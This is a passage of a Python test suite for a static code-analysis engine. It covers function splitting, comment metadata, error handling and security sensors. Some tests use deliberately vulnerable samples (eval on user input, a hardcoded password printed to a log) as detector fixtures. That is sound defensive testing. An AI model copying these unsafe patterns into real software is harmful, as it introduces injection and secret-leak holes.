    """Proves the AppSec sensor detects and mathematically multiplies RCE funnel threats."""
    opt_detector = StructuralExtractor("python", MOCK_LANG_DEFS)
    # Inject the AppSec sensor rule dynamically
    opt_detector.primary_rules["rce_funnel"] = re.compile(r"\b(eval|exec)\b")

    code = "def malicious_funnel(user_input):\n    eval(user_input)\n"
    result = opt_detector.splice(code, "")

    # A single hit is multiplied by 50 in the spatial correlation matrix
    assert result["equations"].get("rce_funnel", 0) >= 50, "AppSec Sensor failed to amplify the RCE Funnel penalty!"


# ==============================================================================
# TEST 19: HARDWARE GUILLOTINE (REGEX CATCH BLOCK)
# ==============================================================================
def test_detector_regex_execution_catch_block():
    """Proves the engine survives a catastrophic regex execution failure during coding analysis."""
    opt_detector = StructuralExtractor("python", MOCK_LANG_DEFS)

    # Create a mock regex object that natively explodes to bypass C-immutability limits
    class ExplodingRegex:
        pattern = "explode"

        def finditer(self, text):
            raise ValueError("Simulated C-Engine Crash")

    # Inject the exploding regex into the primary rules
    opt_detector.languages["python"]["rules"]["branch"] = ExplodingRegex()

    # Run a splice that would normally trigger the 'branch' and 'func_start' rules
    result = opt_detector.splice("def foo():\n    if True:\n        pass\n", "")

    # The engine should catch the crash on the 'branch' rule, log it, and gracefully continue.
    # It shouldn't crash the pipeline, and other rules (like func_start) should still process perfectly.
    assert len(result["functions"]) == 1, "Engine failed to continue parsing after a single regex rule crashed!"
    assert result["equations"].get("branch", 0) == 0, "Exploded rule somehow returned hits!"


# ==============================================================================
# TEST 20: MODE B LISP-FAMILY PARSING (Parenthesis Scoping)
# ==============================================================================
def test_detector_mode_b_lisp_family():
    """Proves Mode B correctly swaps from {} to () for Lisp/Scheme/Clojure languages.

    BUG FIX (2026-08-20): this used to key off a hardcoded `lang_id == "lisp"` string match,
    but "lisp" was never a real key in LANGUAGE_DEFINITIONS (only "scheme" is) -- that branch
    was unreachable dead code in production, and this mock's own `lexical_family` value
    ("lisp_style") was never actually consulted by the old check, so the test was passing for
    the wrong reason. `_slice_by_braces` now keys off `lexical_family` instead; the mock below
    uses "recursive_block_lisp", scheme's real value, so this test validates the actual
    production mechanism.
    """
    MOCK_LANG_DEFS["lisp"] = {
        "lexical_family": "recursive_block_lisp",
        "rules": {"func_start": re.compile(r"^\s*\(\s*defun\s+([a-zA-Z0-9_.-]+)", re.M)},
    }
    opt_detector = StructuralExtractor("lisp", MOCK_LANG_DEFS)
    code = "(defun calculate-total (x y)\n  (+ x y))\n\n(defun isolate-logic ()\n  (print 'done'))\n"

    result = opt_detector.splice(code, "")

    assert len(result["functions"]) == 2, "Failed to cleave Lisp-family parenthesis scopes!"
    names = [f["name"] for f in result["functions"]]
    assert "calculate-total" in names
    assert "isolate-logic" in names


# ==============================================================================
# TEST 21: DECOUPLED COMMENT ANALYSIS (Tech Debt & Graveyards)
# ==============================================================================
def test_detector_comment_analysis_math():
    """Proves the engine accurately tallies structural debt from the isolated comment stream."""
    opt_detector = StructuralExtractor("python", MOCK_LANG_DEFS)

    # Inject comment rules
    opt_detector.primary_rules["planned_debt"] = re.compile(r"\bTODO\b")
    opt_detector.primary_rules["dead_code"] = re.compile(r"^#\s*def\s", re.M)

    comment_stream = "# TODO: Refactor this entire class\n# def old_abandoned_function():\n#     pass\n"

    # Pass an empty equations dict to simulate the handoff from coding_analysis
    equations = {"planned_debt": 0, "dead_code": 0}
    result = opt_detector.comment_analysis(comment_stream, "python", equations)

    assert result["planned_debt"] == 1, "Failed to tally planned tech debt from comments!"
    assert result["dead_code"] == 1, "Failed to tally graveyard (dead code) from comments!"


# ==============================================================================
# TEST 22: EXPLICIT TAXONOMY OVERRIDES
# ==============================================================================
def test_detector_explicit_type_override():
    """Proves the @gal_type decorator overrides standard naming heuristics."""
    opt_detector = StructuralExtractor("python", MOCK_LANG_DEFS)
    code = "def fetch_data():\n    # @gal_type: cryptography\n    return encrypt(data)\n"

    result = opt_detector.splice(code, "")
    func = result["functions"][0]

    # 'fetch' normally classifies as 'io', but the tag should force it to 'cryptography'
    assert func["type_id"] == "cryptography", "Failed to apply explicit @gal_type override!"


# ==============================================================================
# TEST 23: APPSEC ACTIVE HEMORRHAGE SENSOR (RELOCATED, #348)
# ==============================================================================
def test_detector_active_hemorrhage_leak_no_longer_lives_in_detector():
    """
    "The Active Hemorrhage" (secrets correlated with a logging/print sink) has
    moved out of detector.py entirely (#348): its target key,
    "sec_hardcoded_secrets", is the Passive Security Lens Observer name, only
    ever populated by security_lens.py in galaxyscope.py's Phase 5.5 -- data
    that structurally cannot exist yet at the point detector.py's
    coding_analysis() runs. The real, working amplification now lives in
    galaxyscope.py's post-hoc correlation step; see
    test_galaxyscope.py::test_worker_amplifies_active_hemorrhage_post_hoc.

    This test only proves detector.py itself no longer touches this key at
    all -- injecting a fake "sec_hardcoded_secrets" rule directly (as the old
    version of this test did) now just produces a raw, unamplified count.
    """
    opt_detector = StructuralExtractor("c", MOCK_LANG_DEFS)

    opt_detector.primary_rules["sec_hardcoded_secrets"] = re.compile(r"password")
    opt_detector.primary_rules["telemetry"] = re.compile(r"console\.log|printf")

    code = (
        "void log_credentials() {\n"
        "    char* password = 'super_secret'; // Trigger: sec_private_info\n"  # gitleaks:allow
        "    printf(password);                // Trigger: telemetry (sink)\n"
        "}\n"
    )

    result = opt_detector.splice(code, "")

    assert result["equations"].get("sec_hardcoded_secrets", 0) == 2, (
        "detector.py should report only the raw, unamplified hit count (2x 'password') -- "
        "amplification is no longer computed here at all"
    )
    assert result["mitigation_telemetry"].get("amplified_leaks", 0) == 0


# ==============================================================================
# TEST 24: HARVEST ABOVE (GHOST TETHER) & CLASS LINEAGE
# ==============================================================================
def test_detector_harvest_above_and_lineage():
    """Proves the engine can harvest comments sitting ABOVE a function/class, and extract inheritance."""
    opt_detector = StructuralExtractor("c", MOCK_LANG_DEFS)

    # Inject a 2-group regex to trigger the inheritance lineage extractor
    opt_detector.languages["c"]["rules"]["class_start"] = re.compile(r"class\s+(\w+)(?:\s*:\s*public\s+(\w+))?")

    code = (
        "// Architect: Bob\n"
        "class MyDerivedClass : public MyBaseClass {\n"
        "}\n"
        "\n"
        "// This is a C++ function comment\n"
        "void do_something() {\n"
        "}\n"
    )

    # Pass raw_content to enable spatial Ghost Tether mapping
    result = opt_detector.splice(code, code, raw_content=code)

    # Verify Lineage Extraction (Capture Group 2)
    assert "MyBaseClass" in result["metadata"].get("parent_entity", ""), "Failed to extract class inheritance lineage!"

    # Verify Harvest Above
    # We must find the extracted function block and check its docstring
    extracted_docs = [f["docstring"] for f in result["functions"] if "C++ function comment" in f.get("docstring", "")]
    assert len(extracted_docs) > 0, "Failed to harvest comments sitting ABOVE the block!"


def test_detector_lineage_ignores_alternation_shaped_class_start():
    """#1983: an alternation-shaped class_start (name in group 1 OR group 2, never
    both -- fortran MODULE/TYPE, dockerfile bare FROM, lua, abap) must not sweep a
    declaration's own name into parent_entity as if it were an inheritance parent.
    """
    opt_detector = StructuralExtractor("c", MOCK_LANG_DEFS)

    # Fortran-shaped: `MODULE <name>` fills group 1, `TYPE <name>` fills group 2.
    opt_detector.languages["c"]["rules"]["class_start"] = re.compile(r"MODULE\s+(\w+)|TYPE\s+(\w+)")

    code = "MODULE geometry\nTYPE point\nEND TYPE\nEND MODULE\n"
    result = opt_detector.splice(code, code, raw_content=code)

    parent_entity = result["metadata"].get("parent_entity", "")
    assert "geometry" not in parent_entity, "MODULE name (group 1) leaked into parent_entity"
    assert "point" not in parent_entity, "#1983: TYPE name (group 2) leaked into parent_entity as a phantom parent"
    assert parent_entity == "", f"alternation-shaped class_start produced spurious lineage: {parent_entity!r}"


# ==============================================================================
# TEST 25: MULTI-LINE MACRO CONTINUATIONS (MODE B)
# ==============================================================================
def test_detector_mode_b_multiline_macros():
    """Proves the C-Family preprocessor shield correctly handles backslash continuations to protect scope."""
    opt_detector = StructuralExtractor("c", MOCK_LANG_DEFS)
    code = (
        "#define COMPLICATED_MACRO(x) \\\n"
        "    if (x) { \\\n"
        '        printf("Unbalanced brace!"); \\\n'
        "\n"
        "void normal_function() {\n"
        "    int y = 1;\n"
        "}\n"
    )

    result = opt_detector.splice(code, "")

    # If the preprocessor shield fails, the unbalanced '{' inside the macro
    # will destroy the structural parsing of 'normal_function'.
    names = [f["name"] for f in result["functions"]]
    assert "normal_function" in names, "Pre-processor shield failed to protect scope from multi-line macros!"


# ==============================================================================
# TEST 26: GLOBAL DUST (MODE D) & UNTERMINATED BLOCKS (MODE E)
# ==============================================================================
def test_detector_global_dust_and_unterminated():
    """Proves the engine captures trailing/floating code outside of valid scope boundaries."""
    # 1. Mode D: Global Dust (Ruby)
    opt_detector_rb = StructuralExtractor("ruby", MOCK_LANG_DEFS)
    ruby_code = "puts 'This is global dust'\ndef standard_func\n    x = 1\nend\nputs 'This is trailing dust'\n"
    res_rb = opt_detector_rb.splice(ruby_code, "")
    names_rb = [f["name"] for f in res_rb["functions"]]

    assert "__global_context__" in names_rb, "Mode D failed to aggregate global dust into a block!"
    assert "standard_func" in names_rb

    # 2. Mode E: Unterminated Block (SQL without a semicolon)
    opt_detector_sql = StructuralExtractor("sql", MOCK_LANG_DEFS)
    sql_code = "SELECT * FROM forgotten_table WHERE id = 1"

    with patch("gitgalaxy.core.detector.ScopeParsingRegistry.get_mode", return_value="mode_e"):
        res_sql = opt_detector_sql.splice(sql_code, "")

    names_sql = [f["name"] for f in res_sql["functions"]]
    assert any("[Unterminated]" in n for n in names_sql), "Mode E failed to rescue an unterminated SQL block!"


# ==============================================================================
# TEST 27: MULTI-LINE METADATA BLOCK PARSING
# ==============================================================================
def test_detector_metadata_block_parsing():
    """Proves the comment decoder handles multi-line purpose blocks using boundaries."""
    opt_detector = StructuralExtractor("python", MOCK_LANG_DEFS)

    # Inject block-level rules
    opt_detector.primary_rules["_meta_purpose_block"] = re.compile(r"^Purpose:")
    opt_detector.primary_rules["_meta_boundary"] = re.compile(r"^\-\-\-")

    comment_stream = (
        "# Purpose:\n# This is line 1 of the purpose.\n# This is line 2.\n# ---\n# Some other ignored comment.\n"
    )

    meta = opt_detector._decode_comment_stream(comment_stream)

    assert "line 1" in meta.get("purpose", ""), "Failed to read block metadata!"
    assert "line 2" in meta.get("purpose", ""), "Failed to continue reading block metadata!"
    assert "ignored" not in meta.get("purpose", ""), "Failed to stop at the boundary marker!"


def test_detector_metadata_block_terminates_on_trailing_blank_line():
    """
    A blank line AFTER block text has started ends the block (break), with
    no boundary marker needed at all -- distinct from the leading-blank-line
    case below, which must be skipped rather than ending the block early.
    """
    opt_detector = StructuralExtractor("python", MOCK_LANG_DEFS)
    opt_detector.primary_rules["_meta_purpose_block"] = re.compile(r"^Purpose:")
    opt_detector.primary_rules["_meta_boundary"] = None

    comment_stream = "# Purpose:\n# Real purpose text.\n#\n# Some other ignored comment.\n"
    meta = opt_detector._decode_comment_stream(comment_stream)

    assert "Real purpose text" in meta.get("purpose", "")
    assert "ignored" not in meta.get("purpose", ""), (
        "A trailing blank line should end the block, not just the boundary marker!"
    )


def test_detector_metadata_block_skips_leading_blank_lines():
    """A blank line BEFORE any block text has appeared is skipped, not treated as end-of-block."""
    opt_detector = StructuralExtractor("python", MOCK_LANG_DEFS)
    opt_detector.primary_rules["_meta_purpose_block"] = re.compile(r"^Purpose:")
    opt_detector.primary_rules["_meta_boundary"] = None

    comment_stream = "# Purpose:\n#\n# Real purpose text, after a leading blank line.\n"
    meta = opt_detector._decode_comment_stream(comment_stream)

    assert "Real purpose text" in meta.get("purpose", ""), (
        "A leading blank line inside the block should be skipped, not end the block before any text was captured!"
    )


def test_detector_metadata_single_line_purpose_continuation():
    """
    Single-line `Purpose: ...` metadata (not a block) continues accumulating
    unrelated-looking comment lines into a fallback buffer until a blank
    line, a boundary marker, or a block-purpose marker ends it.
    """
    opt_detector = StructuralExtractor("python", MOCK_LANG_DEFS)
    # _meta_purpose_block is deliberately cleared: MOCK_LANG_DEFS is a shared
    # module-level dict and primary_rules is a reference into it, not a copy
    # -- an earlier test in this file sets _meta_purpose_block, which would
    # otherwise leak in here and hijack "Purpose:" into the block branch
    # instead of the single-line branch this test targets.
    opt_detector.primary_rules["_meta_purpose_block"] = None
    opt_detector.primary_rules["_meta_boundary"] = re.compile(r"^\-\-\-")

    comment_stream = "# Purpose: Does the thing.\n# And continues here.\n# ---\n# Not part of it.\n"
    meta = opt_detector._decode_comment_stream(comment_stream)

    purpose = meta.get("purpose", "")
    assert "Does the thing" in purpose
    assert "continues here" in purpose, "Single-line purpose continuation lines should accumulate!"
    assert "Not part of it" not in purpose, "Continuation should stop at the boundary marker!"


def test_detector_metadata_single_line_purpose_terminates_on_blank_line():
    """Same single-line continuation, but terminated by a blank line instead of a boundary."""
    opt_detector = StructuralExtractor("python", MOCK_LANG_DEFS)
    opt_detector.primary_rules["_meta_purpose_block"] = None  # see comment above
    opt_detector.primary_rules["_meta_boundary"] = None

    comment_stream = "# Purpose: Does the thing.\n#\n# Not part of it.\n"
    meta = opt_detector._decode_comment_stream(comment_stream)

    purpose = meta.get("purpose", "")
    assert "Does the thing" in purpose
    assert "Not part of it" not in purpose, "A blank line should terminate single-line purpose continuation!"


# ==============================================================================
# TEST 28: AUTO-HEAL BOOTLOADER
# ==============================================================================
def test_detector_auto_heal_bootloader():
    """Proves the detector attempts to auto-heal by dynamically importing LANGUAGE_DEFINITIONS."""
    # Pass an empty language definition dictionary to trigger the heal
    try:
        opt_detector = StructuralExtractor("python", {})
        # If gitgalaxy is in the PYTHONPATH during testing, it will heal and find the rules
        assert "rules" in opt_detector.languages.get("python", {}) or opt_detector.primary_lang_id == "unknown", (
            "Auto-heal bootloader failed to trigger!"
        )
    except Exception as e:
        pytest.fail(f"Auto-heal bootloader crashed instead of healing: {e}")


# ==============================================================================
# TEST 29: EMBEDDED LANGUAGE PARTITIONING (THE HANDSHAKE STACK)
# ==============================================================================
def test_detector_embedded_language_partitioning():
    """Proves the engine dynamically swaps languages mid-file when it hits an embedded handshake."""
    # Inject a temporary mock definition for javascript
    MOCK_LANG_DEFS["javascript"] = {
        "lexical_family": "c_style_comment",
        "rules": {"func_start": re.compile(r"function\s+([a-zA-Z0-9_]+)\s*\("), "branch": re.compile(r"\bif\b")},
    }

    # We scan an HTML file, but the handshake should route the <script> block to JS
    opt_detector = StructuralExtractor("html", MOCK_LANG_DEFS)

    code = (
        "<html>\n"
        "<body>Hello</body>\n"
        "<script>\n"
        "function hidden_alien_logic() {\n"
        "    if (true) { return 1; }\n"
        "}\n"
        "</script>\n"
        "</html>"
    )

    result = opt_detector.splice(code, "")

    # The detector should have found the JS function inside the HTML file
    assert len(result["functions"]) == 1, "Failed to partition and extract embedded language logic!"
    assert result["functions"][0]["name"] == "hidden_alien_logic", "Failed to extract embedded function name!"
    assert result["equations"].get("branch", 0) == 1, "Failed to apply embedded language regex rules!"


# ==============================================================================
# TEST 30: EXOTIC SEMANTIC EXTRACTION (LUA, ELIXIR, VB)
# ==============================================================================
def test_detector_exotic_semantic_names():
    """Proves the semantic name extractor correctly parses Lua, Elixir, and Visual Basic signatures."""
    opt_detector = StructuralExtractor("unknown", MOCK_LANG_DEFS)

    # Lua
    lua_name = opt_detector._extract_semantic_name("function calculate_physics()", "lua")
    assert lua_name == "calculate_physics", "Failed to extract Lua function name!"

    # Elixir
    elixir_name = opt_detector._extract_semantic_name("defmodule Galaxy.Engine do", "elixir")
    assert elixir_name == "Galaxy.Engine", "Failed to extract Elixir module name!"

    # Visual Basic
    vb_name = opt_detector._extract_semantic_name("Public Sub ExecuteMission()", "vb")
    assert vb_name == "ExecuteMission", "Failed to extract Visual Basic Sub name!"


# ==============================================================================
# TEST 31: SPATIAL CORRELATION EDGE CASES
# ==============================================================================
def test_detector_correlation_edge_cases():
    """Proves the AppSec correlation engine safely handles empty threat vectors without crashing."""
    opt_detector = StructuralExtractor("c", MOCK_LANG_DEFS)

    # Case 1: Empty Targets (No initial threat found)
    unmitigated, mitigated = opt_detector._correlate_signals(targets=[], dampeners=[100, 200])
    assert unmitigated == 0 and mitigated == 0, "Correlation failed on empty targets!"

    # Case 2: Empty Dampeners (Threat found, but no safety mechanism exists)
    unmitigated, mitigated = opt_detector._correlate_signals(targets=[50, 150], dampeners=[])
    assert unmitigated == 2 and mitigated == 0, "Correlation failed to flag unmitigated threats!"


# ==============================================================================
# TEST 32: ALIEN RULE DIAGNOSTICS
# ==============================================================================
def test_detector_unregistered_rule_handling(caplog):
    """Proves the engine safely ignores unregistered regex rules without polluting the schema."""
    MOCK_LANG_DEFS["alien_lang"] = {
        "lexical_family": "single_line_only",
        "rules": {"rogue_unregistered_rule": re.compile(r"alien_syntax")},
    }

    opt_detector = StructuralExtractor("alien_lang", MOCK_LANG_DEFS)

    with caplog.at_level(logging.WARNING):
        result = opt_detector.splice("alien_syntax is here", "")

    # The rule should NOT exist in the final equations output, preserving schema integrity
    assert "rogue_unregistered_rule" not in result["equations"], "Schema polluted by unregistered rule!"

    # The engine should have logged a diagnostic warning
    assert "Unregistered rule" in caplog.text, "Failed to log diagnostic warning for alien rule!"


# ==============================================================================
# TEST 33: CARTOGRAPHY EMPTY STATES & FALLBACKS
# ==============================================================================
def test_spatial_mapper_empty_states_and_fallbacks():
    """Proves the 3D geometry engine handles missing files and zero-magnitude states safely."""
    mapper = SpatialMapper()

    # Case 1: Empty Repository
    assert mapper.map_repository([]) == [], "Spatial Mapper crashed on an empty repository!"

    # Case 2: Empty Hash Jitter
    assert mapper._hash_jitter("", 100.0) == 0.0, "Jitter failed to neutralize empty seeds!"

    # Case 3: Zero Magnitude Fallback
    assert mapper._get_magnitude({}) == 0.0, "Magnitude extraction crashed on an empty node dictionary!"

    # Case 4: Deep Fallback (Using total_control_flow_ratio as a mock fallback if needed)
    assert mapper._get_magnitude({"sum_fxn_impact": 0.0}) == 0.0, "Magnitude extraction failed on zero-impact nodes!"


# ==============================================================================
# TEST 34: UTILITY & EMPTY STATE FALLBACKS
# ==============================================================================
def test_detector_utility_empty_states():
    """Proves utility functions safely handle None/empty values."""
    from gitgalaxy.core.detector import get_token_mass

    assert get_token_mass(None) == 0
    assert get_token_mass("") == 0

    opt = StructuralExtractor("python", MOCK_LANG_DEFS)
    assert opt._extract_semantic_name("just some random text", "ruby") == "Anonymous_Block"


# ==============================================================================
# TEST 35: UNBALANCED SCOPES & EXTREME SHIELDS
# ==============================================================================
def test_detector_unbalanced_and_extreme_shields(caplog):
    """Proves the engine handles unbalanced braces and massive file warnings."""
    opt = StructuralExtractor("c", MOCK_LANG_DEFS)

    # 1. Unbalanced End (No closing brace available in the string)
    idx = opt._find_balanced_end("int main() { printf('hi'); ", 11, "{", "}")
    assert idx == len("int main() { printf('hi'); "), "Failed to break on missing closer!"

    # 2. Massive string warning (> 500,000 chars) to trigger the safety log
    massive_text = "A" * 500001
    with caplog.at_level(logging.WARNING):
        opt._apply_literal_shield(massive_text, "c")
    assert "Extremely long block" in caplog.text, "Failed to log diagnostic warning for massive payloads!"


# ==============================================================================
# TEST 36: DEFENSIVE EXCEPTIONS (CATCH BLOCKS)
# ==============================================================================
def test_detector_defensive_catch_blocks(caplog):
    """Proves the deep regex exception catch blocks prevent pipeline crashes."""
    opt = StructuralExtractor("python", MOCK_LANG_DEFS)

    # 1. coding_analysis catch block
    class ExplodingPattern:
        pattern = "explode"

        def finditer(self, text):
            raise RuntimeError("Coding Analysis Crash")

    opt.languages["python"]["rules"]["branch"] = ExplodingPattern()

    with caplog.at_level(logging.ERROR):
        opt.coding_analysis([("python", "if True:", 0)])

    assert "Regex failure in rule" in caplog.text, "Engine failed to catch and log coding analysis crash!"

    # 2. comment_analysis catch block
    class ExplodingCommentPattern:
        def findall(self, text):
            raise RuntimeError("Comment Analysis Crash")

    opt.languages["python"]["rules"]["planned_debt"] = ExplodingCommentPattern()

    with caplog.at_level(logging.ERROR):
        opt.comment_analysis("TODO: fix", "python", {"planned_debt": 0})

    assert "Comment stream regex failure" in caplog.text, "Engine failed to catch and log comment analysis crash!"


# ==============================================================================
# TEST 37: EMPTY PATTERN CONTINUATIONS
# ==============================================================================
def test_detector_empty_pattern_continuations():
    """Proves that empty or malformed regex patterns are skipped safely."""
    opt = StructuralExtractor("python", MOCK_LANG_DEFS)

    # Inject explicitly empty and null patterns
    opt.languages["python"]["rules"]["empty_rule_1"] = re.compile(r"")
    opt.languages["python"]["rules"]["empty_rule_2"] = re.compile(r"()")
    opt.languages["python"]["rules"]["none_rule"] = None

    # This should run without accumulating any hits and without crashing
    counts, _, _, _, _ = opt.coding_analysis([("python", "code", 0)])

    assert counts.get("empty_rule_1", 0) == 0, "Empty rule falsely triggered a hit!"


# ==============================================================================
# TEST 38: RUBY INLINE MODIFIER (ASSIGNMENT BRANCH)
# ==============================================================================
def test_detector_ruby_inline_assignment_branch():
    """Proves the Ruby mode D scanner handles inline modifiers attached to assignments."""
    opt = StructuralExtractor("ruby", MOCK_LANG_DEFS)

    code = (
        "def test_assignment\n"
        "  x = if condition\n"  # This specific assignment syntax triggers a distinct IF-branch in Mode D
        "    1\n"
        "  end\n"
        "end\n"
    )
    result = opt.splice(code, "")

    assert len(result["functions"]) == 1, "Failed to parse inline assignment modifier block!"
    assert result["functions"][0]["name"] == "test_assignment"


# ==============================================================================
# TEST 39: MEMORY ALLOCATION (NO CLEANUP)
# ==============================================================================
def test_detector_memory_alloc_no_cleanup():
    """Proves the AppSec sensor flags unmitigated memory allocations."""
    opt = StructuralExtractor("c", MOCK_LANG_DEFS)
    code = (
        "void leak_memory() {\n"
        "    void* ptr = malloc(100);\n"  # Trigger memory_alloc, but no free()
        "}\n"
    )
    result = opt.splice(code, "")

    # Verify the memory leak is registered and NOT mitigated
    assert result["equations"].get("memory_alloc", 0) == 1, "Failed to flag unmitigated memory allocation!"
    assert result["mitigation_telemetry"].get("mitigated_memory_allocs", 0) == 0, (
        "Falsely mitigated a true memory leak!"
    )


# ==============================================================================
# TEST 40: GHOST TETHER - HARVEST BELOW (PYTHON DOCSTRINGS)
# ==============================================================================
def test_detector_harvest_below_docstrings():
    """Proves the Ghost Tether correctly harvests comments sitting BELOW the definition (Python)."""
    opt = StructuralExtractor("python", MOCK_LANG_DEFS)
    code = "def process_data():\n    '''\n    This is a python docstring below the def.\n    '''\n    pass\n"
    result = opt.splice(code, "", raw_content=code)

    assert len(result["functions"]) == 1
    docstring = result["functions"][0]["docstring"]
    assert "docstring below the def" in docstring, "Ghost Tether failed to harvest docstrings below the function!"
    # Regression guard for #246: the bare closing "'''" was previously
    # misclassified as an opening marker, letting the scan run past it
    # and swallow subsequent code into the docstring field.
    assert "pass" not in docstring, "Docstring extraction ran past the closing delimiter and swallowed code!"


# ==============================================================================
# TEST 41: SUCCESSFUL TIKTOKEN MASS CALCULATION
# ==============================================================================
def test_detector_tiktoken_mass_success():
    """Proves get_token_mass works when tiktoken is natively available."""
    from gitgalaxy.core.detector import get_token_mass

    # Mock the globals in detector.py to simulate a successful tiktoken import
    with patch("gitgalaxy.core.detector.HAS_TIKTOKEN", True):

        class MockEncoder:
            def encode(self, text, disallowed_special=()):
                return [1, 2, 3, 4, 5]  # Simulate 5 tokens

        with patch("gitgalaxy.core.detector.ENCODER", MockEncoder(), create=True):
            mass = get_token_mass("def mock_func(): pass")
            assert mass == 5, "Token mass calculation failed to use the encoder!"


# ==============================================================================
# TEST 42: METADATA DECODER EXCEPTION HANDLING
# ==============================================================================
def test_detector_metadata_decoder_exceptions(caplog):
    """Proves the metadata decoder survives malformed regex matches."""
    opt = StructuralExtractor("python", MOCK_LANG_DEFS)

    # Inject a broken regex that crashes on .match()
    class ExplodingMatch:
        def match(self, text):
            raise ValueError("Metadata Match Crash")

    opt.primary_rules["_meta_purpose_line"] = ExplodingMatch()

    # The decoder should catch the ValueError and silently ignore the line
    meta = opt._decode_comment_stream("Purpose: This should crash but survive.")

    assert "purpose" not in meta, "Decoder somehow extracted purpose despite the crash!"
    assert meta["ownership"] == "Unknown Architect", "Decoder completely failed instead of continuing safely!"


# ==============================================================================
# TEST 43: SPATIAL MAPPER MISSING KEYS
# ==============================================================================
def test_spatial_mapper_missing_keys():
    """Proves the spatial mapper handles stars with missing path/filename keys."""
    mapper = SpatialMapper()

    # Provide a node with NO path and NO filename
    files = [{"file_impact": 100.0}]

    mapped = mapper.map_repository(files)

    assert len(mapped) == 1
    assert mapped[0]["directory_group"] == "__monolith__", "Failed to default missing paths to the monolith!"


# ==============================================================================
# TEST 44: APPSEC OOM BOMB (SPATIAL CASCADING FLUX)
# ==============================================================================
def test_detector_spatial_oom_bomb_correlation():
    """
    Proves the Spatial Map correctly amplifies State Flux when mutations
    occur within the blast radius of heavy algorithmic branching (OOM Bomb).
    """
    from gitgalaxy.core.detector import StructuralExtractor

    # 1. Happy Path: Mutation trapped inside a loop (Should Amplify)
    opt_oom = StructuralExtractor("python", MOCK_LANG_DEFS)
    # Inject temporary mock rules
    opt_oom.primary_rules["state_mutation"] = re.compile(r"global_list\.append")
    opt_oom.primary_rules["branch"] = re.compile(r"\bwhile\b")

    code_oom = (
        "def memory_leak():\n"
        "    while True:              # Trigger: branch\n"
        "        global_list.append(x) # Trigger: state_mutation (inside branch)\n"
    )
    res_oom = opt_oom.splice(code_oom, "")

    # A single state_mutation hit is recorded as 1 (#2813: a count is a count).
    # The AppSec multiplier (cascading_flux * 2) lives in the weighted view: >= 3.
    assert res_oom["equations"].get("state_mutation", 0) == 1, (
        "Recorded state_mutation must be the raw hit count, not the amplified figure (#2813)"
    )
    assert res_oom["mitigation_telemetry"].get("amplified_cascading_flux", 0) >= 1, (
        "Failed to log the OOM Bomb telemetry!"
    )
    assert weighted_count(res_oom["equations"], res_oom["mitigation_telemetry"], "state_mutation") >= 3, (
        "Spatial correlation failed to amplify the OOM Bomb (Cascading Flux) in the weighted view!"
    )

    # 2. Unhappy Path: Mutation far away from the loop (Should NOT Amplify)
    opt_safe = StructuralExtractor("python", MOCK_LANG_DEFS)
    opt_safe.primary_rules["state_mutation"] = re.compile(r"global_list\.append")
    opt_safe.primary_rules["branch"] = re.compile(r"\bwhile\b")

    # Put 200 lines of safe padding between them to exceed the 150-char blast radius
    padding = "    pass\n" * 200
    code_safe = (
        "def safe_mutation():\n"
        "    global_list.append(x) # Trigger: state_mutation\n"
        f"{padding}"
        "    while True:              # Trigger: branch (far away)\n"
        "        pass\n"
    )
    res_safe = opt_safe.splice(code_safe, "")

    # Because they are spatially separated, no amplification should occur. Total = 1.
    assert res_safe["equations"].get("state_mutation", 0) == 1, (
        "Spatial correlation falsely amplified an isolated state mutation!"
    )
    assert res_safe["mitigation_telemetry"].get("amplified_cascading_flux", 0) == 0, (
        "Falsely logged OOM Bomb telemetry on safe code!"
    )


# ==============================================================================
# TEST 45: ZERO-BRANCH MASSIVE STATE (OOM BOMB BYPASS)
# ==============================================================================
def test_detector_zero_branch_massive_state():
    """
    Proves that a file with massive state mutations but ZERO algorithmic branches
    safely bypasses the spatial OOM Bomb radar without throwing KeyErrors.
    """
    from gitgalaxy.core.detector import StructuralExtractor

    opt_detector = StructuralExtractor("python", MOCK_LANG_DEFS)

    # Inject mock rules
    opt_detector.primary_rules["state_mutation"] = re.compile(r"global_list\.append")
    opt_detector.primary_rules["branch"] = re.compile(r"\b(while|for)\b")

    # Generate 100 state mutations with no loops
    mutations = "    global_list.append(x)\n" * 100
    code = f"def init_massive_data():\n{mutations}"

    result = opt_detector.splice(code, "")

    # The raw mutations should be counted, but the OOM Bomb telemetry must be exactly 0
    assert result["equations"].get("state_mutation", 0) == 100, (
        "Detector failed to count the raw, unamplified state mutations!"
    )
    assert result["mitigation_telemetry"].get("amplified_cascading_flux", 0) == 0, (
        "Detector falsely amplified an OOM Bomb in a file with no algorithmic loops!"
    )


# ==============================================================================
# TEST 46: EXACT LOC MAPPING (Offset to LOC)
# ==============================================================================
def test_detector_exact_loc_mapping():
    """Proves the coding_analysis phase accurately converts regex offsets to line numbers."""
    from gitgalaxy.core.detector import StructuralExtractor

    opt_detector = StructuralExtractor("python", MOCK_LANG_DEFS)

    # Inject rules for testing
    opt_detector.primary_rules["sec_hardcoded_secrets"] = re.compile(r"password")
    opt_detector.primary_rules["high_risk_execution"] = re.compile(r"eval")

    code = (
        "def safe_func():\n"  # Line 1
        "    pass\n"  # Line 2
        "\n"  # Line 3
        "def bad_func():\n"  # Line 4
        "    x = 'password'\n"  # Line 5 (sec_hardcoded_secrets)
        "    eval(x)\n"  # Line 6 (high_risk_execution)
    )

    # Manually run coding analysis
    segments = [("python", code, 0)]
    counts, mitigations, spatial_maps, parents, threat_locations = opt_detector.coding_analysis(segments)

    # Verify the exact line numbers were captured
    assert "sec_hardcoded_secrets" in threat_locations, "Failed to map threat location!"
    assert threat_locations["sec_hardcoded_secrets"][0] == 5, (
        f"Expected line 5, got {threat_locations['sec_hardcoded_secrets'][0]}"
    )
    assert threat_locations["high_risk_execution"][0] == 6, "Failed to map subsequent line threat!"


# ==============================================================================
# TEST: DOCSTRING EXTRACTION STOPS AT A STAND-ALONE CLOSING """ (#246)
# ==============================================================================
def test_detector_docstring_stops_at_standalone_closing_triple_quote():
    """
    Regression test for #246: the exact PEP 257 shape from the bug report —
    opening \"\"\" alone, summary line, closing \"\"\" alone — must not let
    the scan run past the closing line into subsequent code.
    """
    opt = StructuralExtractor("python", MOCK_LANG_DEFS)
    code = 'def foo():\n    """\n    Summary line.\n    """\n    return 1\n'
    result = opt.splice(code, "", raw_content=code)

    docstring = result["functions"][0]["docstring"]
    assert "Summary line." in docstring
    assert "return 1" not in docstring, "Docstring extraction swallowed the function body past the closing delimiter!"


def test_detector_single_line_docstring_still_terminates_correctly():
    """
    Regression guard for #246: confirms the len(nxt) > 3 single-line-docstring
    check still works correctly under the refactored state tracking — a
